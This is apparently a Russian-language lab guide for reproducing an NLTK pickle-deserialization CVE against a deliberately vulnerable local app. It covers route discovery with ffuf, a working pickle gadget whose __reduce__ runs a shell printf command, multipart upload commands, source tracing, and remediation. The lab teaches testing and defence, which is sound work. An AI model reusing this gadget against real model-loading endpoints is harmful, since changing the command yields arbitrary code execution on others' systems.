# LAB-06 — Небезопасная десериализация NLTK (CWE-502 / CVE-2026-78683)

В Blackbox сначала обнаружить фактический upload workflow. Адрес изолированного лабораторного обработчика не является начальной точкой разведки и проверяется после обнаружения поверхности.
**Граница PoC:** используется фактический `TransitionParser.parse()` из NLTK; пустой список dependency graphs исключает inference и оставляет только уязвимую десериализацию модели

## 1. Цель

Проверить, достигает ли контролируемый модельный файл уязвимого вызова `TransitionParser.parse()` в NLTK 3.9.4. Метод загружает модель через `pickle_load()` с `restricted=False`. Для PoC передаётся пустой список dependency graphs: это заставляет метод выполнить десериализацию, но не запускает inference и не требует обученной модели. Маркерный файл создаётся в temp-каталоге процесса и удаляется обработчиком после проверки.

## 2. Подготовка

**Общая подготовка Kali, запуск уязвимого overlay, synthetic accounts и cookie sessions:** [KALI-QUICKSTART.md](KALI-QUICKSTART.md). Выполните разделы 1–4 перед аутентифицированными проверками; для анонимных LAB cookie jar не требуется.


Использовать vulnerable overlay, тестовую учётную запись, loopback-only адрес и отдельную лабораторную БД. В изолированном наборе зависимостей должны присутствовать NLTK 3.9.4 и его обязательные runtime-зависимости (`click`, `joblib`, `regex`, `tqdm`). В vulnerable Dockerfile они перечисляются явно, поскольку установка выполняется с `--no-deps`; отсутствие этих библиотек может прервать импорт NLTK до вызова уязвимого метода. Проверить отсутствие публичного ingress. Записать commit SHA и фактический image ID.

## 3. Blackbox — разведка импорта моделей из Kali

### 3.0 Самостоятельное обнаружение HTTP-маршрута до проверки уязвимости

На этом этапе endpoint ещё неизвестен. Не копируйте путь из разделов эксплуатации и не отправляйте запросы на предполагаемый маршрут. Сначала соберите фактическую поверхность приложения: HTML-ссылки, form actions, подключённые ресурсы и результаты ограниченного content discovery. Весь поиск ниже ограничен локальным vulnerable overlay на TCP 8001.

```bash
curl -sS -D lab-recon-root.headers -o lab-recon-root.html http://127.0.0.1:8001/
head -n 1 lab-recon-root.headers
grep -Eo '(href|src|action)="[^"]+"' lab-recon-root.html | sort -u
curl -sS -D lab-recon-robots.headers -o lab-recon-robots.txt http://127.0.0.1:8001/robots.txt
curl -sS -D lab-recon-sitemap.headers -o lab-recon-sitemap.xml http://127.0.0.1:8001/sitemap.xml
printf '%s\n' '_lab' 'api' 'control' 'library' 'accounts' > lab-route-prefixes.txt
printf '%s\n' 'admin' 'redirect' 'csrf' 'idor' 'rce' 'cve' 'sqli' 'upload' > lab-route-groups.txt
printf '%s\n' 'change-state' 'playlists' 'evaluate' 'nltk-model' 'requests-redirect' 'mime' 'django-truncatechars-html' > lab-route-actions.txt
ffuf -w lab-route-prefixes.txt:P -w lab-route-groups.txt:G -u 'http://127.0.0.1:8001/P/G/' -mode clusterbomb -mc all -fc 404 -rate 5 -t 5 -of json -o lab-recon-two-level.json
ffuf -w lab-route-prefixes.txt:P -w lab-route-groups.txt:G -w lab-route-actions.txt:A -u 'http://127.0.0.1:8001/P/G/A/' -mode clusterbomb -mc all -fc 404 -rate 5 -t 5 -of json -o lab-recon-three-level.json
jq -r '.results[] | [.status, .url, .length] | @tsv' lab-recon-two-level.json lab-recon-three-level.json | sort -u
```

Сопоставьте найденные пути с назначением этой LAB по названию ресурса, форме, параметрам и HTTP-методу. Для каждой кандидатной страницы/формы выполните обычный пользовательский workflow в браузере Kali и подтвердите запрос в DevTools → Network; CLI-альтернатива — повторить только уже обнаруженный безопасный GET через `curl -i`. Если маршрут не появился в HTML, robots/sitemap, опубликованной API-схеме или результатах ffuf, это означает, что Blackbox discovery пока не установил его адрес: не подменяйте этот результат заранее известным URL. Зафиксируйте источник каждого обнаружения и только после подтверждения переходите к профильной проверке. Для закрытых/непубликуемых лабораторных маршрутов отдельно отметьте ограничение Blackbox и подтвердите фактическую регистрацию маршрута на Whitebox-этапе через Django URL resolver.

### 3.1 Обнаружение загрузочного workflow

Откройте приложение в обычном браузере Kali и просмотрите DevTools → Network; Burp Proxy — необязательная альтернатива. Пройдите доступные функции библиотеки, импорта и загрузки. Найдите фактические import/upload запросы и запишите URL, метод, имя multipart field, расширение, MIME, размер, роль и ответ. Отдельно установите, принимает ли найденный штатный workflow именно NLTK-модель: обычная загрузка аудио или другого файла не доказывает наличие NLTK sink. Если upload UI не найден, проверьте HTML/JS, OpenAPI и ограниченный ffuf discovery на локальном http://127.0.0.1:8001. Не начинайте с заранее подставленного URL.

Команды для этого этапа (Kali, только локальный стенд):

```bash
curl -sS -i "http://127.0.0.1:8001/"
curl -sS "http://127.0.0.1:8001/" | grep -Eo '(href|src|action)="[^"]+"' | sort -u
curl -sS -i "http://127.0.0.1:8001/api/docs/"
curl -sS -i "http://127.0.0.1:8001/api/v1/openapi.json"
test -r /usr/share/seclists/Discovery/Web-Content/common.txt
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u "http://127.0.0.1:8001/FUZZ" -mc all -fc 404 -rate 5 -t 5
```

ffuf выдаёт только кандидатов. Подтвердите каждый путь curl -i и реальным workflow браузера. Не отправляйте pickle на штатные upload endpoints, пока отдельно не установлено, что endpoint предназначен для NLTK-моделей.

### 3.2 Baseline и проверка версии поведения

1. Подготовить маленький невалидный pickle для negative control. Команда создаёт только файл из сериализованного пустого словаря:

   ```bash
   python3 - <<'PY'
   import pickle
   from pathlib import Path
   Path("lab-model-invalid.pkl").write_bytes(pickle.dumps({}))
   PY
   file lab-model-invalid.pkl
   sha256sum lab-model-invalid.pkl
   ```

2. Отправить negative-control файл только на обнаруженный изолированный маршрут LAB. Он должен завершиться контролируемой ошибкой, не traceback:

   ```bash
   curl -sS -D lab06-invalid.headers -o lab06-invalid.json -b reader.cookies -F 'model=@lab-model-invalid.pkl;type=application/octet-stream' http://127.0.0.1:8001/_lab/cve/nltk-model/
   head -n 1 lab06-invalid.headers
   cat lab06-invalid.json
   ```

   Этот маршрут является специальным upstream fixture. Не отправляйте pickle на штатные audio upload endpoints.

3. Создать локальный benign marker payload inline-командой Python в Kali. Отдельный checkout проекта и перенос генератора на Kali не требуются. Payload использует только фиксированный printf, создающий один marker-файл в /tmp:

   ```bash
   python3 - <<'PY'
   import pickle
   import subprocess
   from pathlib import Path

   class MarkerPayload:
       def __reduce__(self):
           command = "printf NLTK-CVE-78683-OK > /tmp/nltk-cve-78683-lab-proof.txt"
           return (subprocess.check_output, (["/bin/sh", "-c", command],))

   Path("lab-model.pkl").write_bytes(pickle.dumps(MarkerPayload()))
   PY
   ```

4. Перед отправкой проверить __reduce__ и содержимое артефакта. Payload должен содержать только указанную фиксированную команду printf; он не читает файлы, секреты и environment, не открывает сеть и не создаёт persistence:

   ```bash
   python3 -m pickletools lab-model.pkl | sed -n '1,100p'
   sha256sum lab-model.pkl
   file lab-model.pkl
   ```

   Обработчик читает и удаляет marker-файл после обработки. Не заменяйте команду на другие операции и не используйте сторонние pickle.

### 3.3 Безопасное подтверждение CVE

Для подтверждения именно upstream CVE используйте отдельный изолированный маршрут LAB POST /_lab/cve/nltk-model/. Это специальный PoC endpoint, а не утверждение о том, что штатная загрузка Playlist Bridge обрабатывает NLTK-модели. В Blackbox сначала обнаружьте маршрут через доступную навигацию, HTML/JS, OpenAPI или ограниченный discovery; если маршрут не обнаружен, зафиксируйте это ограничение и не подменяйте его предположением.

1. Отправить созданный benign payload с reader session:

   ```bash
   curl -sS -D lab06-nltk.headers -o lab06-nltk.json -b reader.cookies -F 'model=@lab-model.pkl;type=application/octet-stream' http://127.0.0.1:8001/_lab/cve/nltk-model/
   head -n 1 lab06-nltk.headers
   cat lab06-nltk.json
   sha256sum lab06-nltk.headers lab06-nltk.json lab-model.pkl
   ```

2. Положительное доказательство — ответ содержит deserialization_path=TransitionParser.parse и proof=NLTK-CVE-78683-OK; это подтверждает достижение upstream vulnerable method на изолированном endpoint. Само по себе оно не доказывает уязвимость штатного бизнес-workflow. Если marker отсутствует или получен HTTP 400, зафиксируйте фактический результат как неподтверждённый.

3. Сохранить обезличенные request/response, точную версию NLTK и SHA-256 payload. Команды читают только версию пакета и вычисляют хеш созданного benign payload/ответа:

   ```bash
   python3 -c 'import nltk; print("NLTK_VERSION=", nltk.__version__)'
   sha256sum lab-model.pkl lab06-nltk.headers lab06-nltk.json
   ```

   Не используйте сторонние pickle и не расширяйте PoC.

### Командный сценарий: разведка загрузочного workflow

```bash
curl -sS -i http://127.0.0.1:8001/
curl -sS -i http://127.0.0.1:8001/api/docs/
curl -sS -i http://127.0.0.1:8001/api/v1/openapi.json
curl -sS http://127.0.0.1:8001/ | grep -Ein '<form|type=.file|enctype=.multipart/form-data|model|upload'
```

**Пояснение каждой команды:**

- `curl -sS -i http://127.0.0.1:8001/` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/`. `-sS` скрывает progress meter и показывает ошибки; `-i` включает status и headers.
- `curl -sS -i http://127.0.0.1:8001/api/docs/` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/api/docs/`. `-sS` скрывает progress meter и показывает ошибки; `-i` включает status и headers.
- `curl -sS -i http://127.0.0.1:8001/api/v1/openapi.json` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/api/v1/openapi.json`. `-sS` скрывает progress meter и показывает ошибки; `-i` включает status и headers.
- `curl -sS http://127.0.0.1:8001/ | grep -Ein '<form|type=.file|enctype=.multipart/form-data|model|upload'` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/`. `-sS` скрывает progress meter и показывает ошибки.


Если пользовательский интерфейс не предоставляет импорт NLTK-модели, зафиксируйте это как ограничение Blackbox. Следующая проверка относится к изолированному upstream fixture endpoint и не доказывает достижимость через обычную бизнес-функцию.


### 3.4 Blackbox-гипотеза

Если маркер появляется после вызова `TransitionParser.parse()` с загруженным файлом, подтверждено выполнение pickle gadget во время десериализации. Сам факт приёма файла или HTTP 200 не доказывает эксплуатацию.
### 3.5 Эксплуатация уязвимости в Blackbox

Создайте учебный pickle только штатным генератором репозитория и загрузите его в локальный LAB endpoint. Payload выводит фиксированный маркер и не выполняет произвольных действий.

```bash
python3 tools/generate_nltk_cve_payload.py /tmp/lab06-exploit.pkl
curl -sS -D lab06-exploit.headers -o lab06-exploit.json -b reader.cookies -F 'model=@/tmp/lab06-exploit.pkl;filename=lab06-exploit.pkl;type=application/octet-stream' http://127.0.0.1:8001/_lab/cve/nltk-model/
head -n 1 lab06-exploit.headers
grep -F 'NLTK-CVE-78683-OK' lab06-exploit.json
rm -f /tmp/lab06-exploit.pkl
```

Маркер подтверждает прохождение pickle через уязвимый NLTK model-loading path. Используйте только созданный генератором файл; не загружайте чужие pickle-модели.


## 4. Whitebox — первопричина

1. Проверить requirements-vulnerable.txt, обязательные runtime-зависимости NLTK и фактическую версию пакета в контейнере:

   ```bash
   rg -n -i 'nltk' requirements*.txt Dockerfile*
   docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import nltk; print('NLTK_VERSION=', nltk.__version__)"
   ```

2. Проследить маршрут /_lab/cve/nltk-model/ до insecure_nltk_model_import:

   ```bash
   rg -n -C 4 'nltk-model|insecure_nltk_model_import' config/vulnerable_urls.py transfer
   ```

3. Подтвердить путь insecure_nltk_model_import → TransitionParser.parse([], model_path) → pickle_load(f) с параметром restricted=False по исходнику установленной версии NLTK:

   ```bash
   docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import inspect; from nltk.parse.transitionparser import TransitionParser; print(inspect.getsource(TransitionParser.parse))"
   docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import inspect; from nltk.data import pickle_load; print(inspect.getsource(pickle_load))"
   ```

   Сверьте фактический код установленного пакета, а не только документацию. Сохраните версии и фрагменты, относящиеся к десериализации; не загружайте сторонние pickle.

4. Сопоставить вызов с официальным advisory NLTK GHSA-rhp5-r9x4-f5g2 / CVE-2026-78683. Команда фиксирует метаданные установленной версии для отчёта:

   ```bash
   docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -m pip show nltk
   ```

   Сверьте affected/fixed versions с advisory и укажите дату проверки источника. Не переносите вывод о версии на другие версии NLTK без проверки.

5. Зафиксировать границу: LAB вызывает upstream TransitionParser.parse() напрямую из изолированного endpoint; пустой список dependency graphs исключает inference. Проверьте, что штатные бизнес-маршруты не вызывают этот parser:

   ```bash
   rg -n 'TransitionParser|pickle_load|nltk\.parse|nltk\.data' transfer config --glob '*.py'
   ```

   Это подтверждает уязвимый метод библиотеки в лабораторном маршруте, но не означает, что штатные бизнес-функции Playlist Bridge используют NLTK.

Проверка версии зависимости выполняется на Docker-хосте только для Whitebox-инвентаризации; все HTTP-разведка и эксплуатационные запросы выполняются из Kali Linux:

```powershell
rg -n "nltk|TransitionParser|pickle_load|insecure_nltk_model_import" requirements*.txt Dockerfile* config transfer scripts
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import nltk; print('NLTK_VERSION=', nltk.__version__)"
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -m pip show nltk
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py test transfer.tests.test_broken_lab.BrokenLabCveTests
```

**Пояснение каждой команды:**

- `rg -n "nltk|TransitionParser|pickle_load|insecure_nltk_model_import" requirements*.txt Dockerfile* config transfer scripts` — `rg` ищет вызов/функцию в исходниках и показывает файл/строку.
- `docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import nltk; print('NLTK_VERSION=', nltk.__version__)"` — Команда управляет Compose-профилем. `-f` выбирает базовый Compose и vulnerable overlay; `exec` запускает команду в работающем контейнере.
- `docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -m pip show nltk` — Команда управляет Compose-профилем. `-f` выбирает базовый Compose и vulnerable overlay; `exec` запускает команду в работающем контейнере.
- `docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py test transfer.tests.test_broken_lab.BrokenLabCveTests` — Команда управляет Compose-профилем. `-f` выбирает базовый Compose и vulnerable overlay; `exec` запускает команду в работающем контейнере; `manage.py test` запускает названный regression test.


rg показывает места объявления зависимости и вызова sink; Python-команды выводят версию и metadata пакета; тестовый класс подтверждает уязвимое поведение ветки broken, а не исправление.

```text
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import nltk; print(nltk.__version__)"
```

## 5. Оценка риска

- **CWE-502:** Deserialization of Untrusted Data.
- **CVE-2026-78683:** affected NLTK `<=3.9.4`, fixed в `3.10.0`. Upstream CVSS 3.1: 9.6 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:H`); CVSS 4.0: 9.4 (`CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:P/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H`). Это upstream оценки, а не автоматически app-level score. Официальный advisory: [GHSA-rhp5-r9x4-f5g2](https://github.com/nltk/nltk/security/advisories/GHSA-rhp5-r9x4-f5g2); уязвимый upstream source: [NLTK 3.9.4 `transitionparser.py`](https://github.com/nltk/nltk/blob/3.9.4/nltk/parse/transitionparser.py).
- Подтверждено только поведение конкретного sink и маркерного артефакта.
- Условия: endpoint достижим, файл контролируется атакующим, уязвимая реализация присутствует.
- Не утверждать, что штатная бизнес-функция Playlist Bridge использует NLTK, если это не доказано.

### Командный сценарий: создание и отправка безопасного marker-payload

```bash
python3 - <<'PY'
import pickle
import subprocess

class Marker:
    def __reduce__(self):
        return subprocess.check_output, (
            ["/bin/sh", "-c", "printf NLTK-CVE-78683-OK > /tmp/nltk-cve-78683-lab-proof.txt"],
        )

with open("lab06-benign-model.pkl", "wb") as stream:
    pickle.dump(Marker(), stream)
PY
file lab06-benign-model.pkl
sha256sum lab06-benign-model.pkl
curl -sS -D lab06-nltk.headers -o lab06-nltk.json -b reader.cookies -F 'model=@lab06-benign-model.pkl;filename=lab06-benign-model.pkl;type=application/octet-stream' http://127.0.0.1:8001/_lab/cve/nltk-model/
rm -f lab06-benign-model.pkl
```

**Пояснение каждой команды:**

- `python3 - <<'PY'` — Выполняет указанную проверку в рамках текущего шага; область действия ограничена локальным тестовым стендом.
- `import pickle` — Выполняет указанную проверку в рамках текущего шага; область действия ограничена локальным тестовым стендом.
- `import subprocess` — Выполняет указанную проверку в рамках текущего шага; область действия ограничена локальным тестовым стендом.
- `class Marker:` — Выполняет указанную проверку в рамках текущего шага; область действия ограничена локальным тестовым стендом.
- `def __reduce__(self):` — Выполняет указанную проверку в рамках текущего шага; область действия ограничена локальным тестовым стендом.
- `return subprocess.check_output, (` — Выполняет указанную проверку в рамках текущего шага; область действия ограничена локальным тестовым стендом.
- `["/bin/sh", "-c", "printf NLTK-CVE-78683-OK > /tmp/nltk-cve-78683-lab-proof.txt"],` — Выполняет указанную проверку в рамках текущего шага; область действия ограничена локальным тестовым стендом.
- `)` — Выполняет указанную проверку в рамках текущего шага; область действия ограничена локальным тестовым стендом.
- `with open("lab06-benign-model.pkl", "wb") as stream:` — Выполняет указанную проверку в рамках текущего шага; область действия ограничена локальным тестовым стендом.
- `pickle.dump(Marker(), stream)` — Выполняет указанную проверку в рамках текущего шага; область действия ограничена локальным тестовым стендом.
- `PY` — Выполняет указанную проверку в рамках текущего шага; область действия ограничена локальным тестовым стендом.
- `file lab06-benign-model.pkl` — `file` определяет фактический тип файла по содержимому.
- `sha256sum lab06-benign-model.pkl` — `sha256sum` вычисляет SHA-256 артефактов для поля доказательств.
- `curl -sS -D lab06-nltk.headers -o lab06-nltk.json -b reader.cookies -F 'model=@lab06-benign-model.pkl;filename=lab06-benign-model.pkl;type=application/octet-stream' http://127.0.0.1:8001/_lab/cve/nltk-model/` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/_lab/cve/nltk-model/`. `-sS` скрывает progress meter и показывает ошибки; `-D` сохраняет headers; `-o` сохраняет body; `-b` отправляет cookies из jar; `-F` отправляет multipart/form-data.
- `rm -f lab06-benign-model.pkl` — `rm -f` удаляет только перечисленные временные артефакты.


Ожидается JSON с `deserialization_path=TransitionParser.parse` и proof `NLTK-CVE-78683-OK`. Handler удаляет marker в блоке finally. Payload создаёт только один фиксированный временный файл; не используйте чужие pickle, чтение файлов, секретов или сетевые вызовы.


## 6. Рекомендации по устранению уязвимости и ретест

Для устранения CVE-2026-78683 минимальная исправленная версия — NLTK `3.10.0`; однако для актуального защищённого развёртывания не следует останавливаться на `3.10.0`: использовать поддерживаемую версию не ниже `3.10.3` с учётом последующих исправлений небезопасной pickle-десериализации и проверять актуальные advisories перед фиксацией версии. По возможности полностью исключить загрузку pickle из недоверенных источников, контролировать происхождение и целостность моделей, ограничить права процесса и вынести обработку моделей в изолированный worker. Пересобрать образ, проверить фактическую версию и повторить тот же payload: запрещённый global должен отклоняться до создания marker-файла. Отдельно проверить легитимный импорт доверенной модели.

### Командный сценарий: проверка версии NLTK и retest

```powershell
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import nltk; print('NLTK:', nltk.__version__)"
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py test transfer.tests.test_broken_lab.BrokenLabCveTests
curl.exe -sS -i -b reader.cookies -F "model=@lab06-benign-model.pkl;filename=lab06-benign-model.pkl;type=application/octet-stream" http://127.0.0.1:8000/_lab/cve/nltk-model/
```

**Пояснение каждой команды:**

- `docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import nltk; print('NLTK:', nltk.__version__)"` — Команда управляет Compose-профилем. `-f` выбирает базовый Compose и vulnerable overlay; `exec` запускает команду в работающем контейнере.
- `docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py test transfer.tests.test_broken_lab.BrokenLabCveTests` — Команда управляет Compose-профилем. `-f` выбирает базовый Compose и vulnerable overlay; `exec` запускает команду в работающем контейнере; `manage.py test` запускает названный regression test.
- `curl.exe -sS -i -b reader.cookies -F "model=@lab06-benign-model.pkl;filename=lab06-benign-model.pkl;type=application/octet-stream" http://127.0.0.1:8000/_lab/cve/nltk-model/` — Отправляет HTTP-запрос на `http://127.0.0.1:8000/_lab/cve/nltk-model/`. `-sS` скрывает progress meter и показывает ошибки; `-i` включает status и headers; `-b` отправляет cookies из jar; `-F` отправляет multipart/form-data.


Тест на broken проверяет намеренно уязвимый путь. HTTP 404 на защищённом порту подтверждает только изоляцию endpoint; исправление подтверждается обновлением NLTK до поддерживаемой исправленной версии и отдельным regression test, который не допускает небезопасную десериализацию.


## 7. Материалы для отчётной документации

Приложить HTTP multipart request/response, SHA-256 артефакта, исходник генератора, фактическую версию NLTK, фрагмент call chain, advisory и вывод теста.

> Blackbox-этап показал [фактический ответ]. Whitebox-анализ подтвердил путь `TransitionParser.parse()` → `pickle_load()` в NLTK [версия]. Маркерный файл [SHA-256] вызвал [результат]. Тест подтверждает upstream vulnerable method на изолированном endpoint; использование NLTK в иных бизнес-функциях оценивается отдельно.

## полный паспорт тест-кейса

### Сбор данных и заполнение паспорта по фактическому прогону

На Docker-хосте из корня checkout выполните:

```powershell
git branch --show-current
git rev-parse HEAD
Get-Date -Format o
docker compose -f compose.yaml -f compose.vulnerable.yaml ps
```

В Kali из каталога с доказательствами выполните:

```bash
sha256sum lab06-nltk.headers lab06-nltk.json
```

Команды фиксируют ветку, commit SHA, время, состояние сервисов и SHA-256 артефактов. В паспорт перенесите точные URL/методы, фактические ответы и хэши; cookie jars и credentials не прикладывайте. CVSS не выводите автоматически из CWE/CVE.



| Поле | Заполняемые сведения |
|---|---|
| ID / название | LAB-06 — Небезопасная десериализация NLTK |
| Объект / версия | Playlist Bridge, broken; NLTK [фактическая версия]; commit [SHA] |
| Методика | Blackbox → Whitebox → dependency fix → retest |
| Точка входа / метод | POST /_lab/cve/nltk-model/; multipart model |
| CWE / CVE | CWE-502 / CVE-2026-78683 |
| OWASP WSTG | OWASP WSTG latest (рабочая редакция 2026): WSTG-INJT-20 — Insecure Deserialization; при оформлении результата зафиксировать дату и редакцию каталога, поскольку latest может изменяться. |
| MITRE ATT&CK | Не назначается автоматически: локальный PoC и CWE/CVE сами по себе не доказывают конкретную технику ATT&CK; указывать технику только при совпадении с фактически наблюдавшимся поведением. |
| CVSS | Upstream CVSS 3.1: 9.6 и CVSS 4.0: 9.4; app-level score пересчитать с учётом обязательной аутентификации endpoint и фактического пути загрузки |
| Актив / CIA | Процесс web-контейнера, модельный артефакт и доступные процессу ресурсы |
| Предусловия / роль | [аутентификация, доступ к upload endpoint, лимит файла, версия NLTK] |
| Инструменты и версии | [Burp/curl/Python/Docker, генератор payload, версии] |
| Разведка | [upload surface, формат, ограничения, baseline легитимной модели] |
| Гипотеза | [загруженный файл достигает `TransitionParser.parse()` и вызывает небезопасную десериализацию] |
| Шаги | [генерация marker pickle, multipart upload, вызов `TransitionParser.parse()` с пустым dependency-graph list, фиксация ответа] |
| Контрольный сценарий | [легитимный доверенный артефакт или безопасный отказ] |
| Ожидаемый результат | [маркерный результат на зафиксированной уязвимой версии] |
| Фактический результат | [версия, HTTP status, proof; без дополнительных payload effects] |
| Доказательства | [payload SHA-256, request/response, pip show, timestamp] |
| Статус | [CVE method reproduced / not reproduced / patched version blocks marker] |
| Whitebox-причина | [endpoint → `TransitionParser.parse()` → `pickle_load(f, restricted=False)`] |
| Влияние CIA | [выполнение в контексте процесса при достижимости sink] |
| Границы | [изолированный endpoint подтверждает upstream method; пустой graph list исключает inference; не утверждать использование NLTK другими бизнес-функциями без отдельного call-path evidence] |
| Риск | [версия advisory и применимость к приложению] |
| Исправление | Обновить до исправленной версии и исключить десериализацию недоверенных моделей |
| Retest | [тот же benign marker не исполняется; легитимный workflow работает] |
| Регрессия | [импорт доверенных данных и штатные функции] |
| Итог | [приложение уязвимо / демонстрация библиотеки / не подтверждено] |

**Шаблон описания результата:** «В LAB-06 проверена обработка модельного файла библиотекой NLTK [версия]. Blackbox-запрос привёл к [результат]. Whitebox-анализ показал достижение [sink] и сопоставление версии с CVE-2026-78683. При этом [указать, доказана ли связь с бизнес-функцией приложения]. После обновления до [версия] повторный benign marker test дал [результат]».

**Приложения:** E-01 upload request/response; E-02 генератор и SHA-256 артефакта; E-03 версия зависимости; E-04 upstream advisory/call chain; E-05 diff и retest. Не публиковать payload, содержащий реальные команды/данные; использовать только безопасный маркер.

## Дополнительная очистка локальных HTTP evidence

После удаления PoC-файлов и marker из основных шагов удалите результаты discovery и HTTP-ответы. Общий `reader.cookies` не удаляйте:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "from pathlib import Path; Path('/tmp/nltk-cve-78683-lab-proof.txt').unlink(missing_ok=True)"
rm -f lab-recon-root.headers lab-recon-root.html lab-recon-robots.headers lab-recon-robots.txt lab-recon-sitemap.headers lab-recon-sitemap.xml lab-recon-two-level.json lab-recon-three-level.json lab-route-prefixes.txt lab-route-groups.txt lab-route-actions.txt lab06-invalid.headers lab06-invalid.json lab06-nltk.headers lab06-nltk.json lab06-exploit.headers lab06-exploit.json /tmp/lab06-exploit.pkl
```
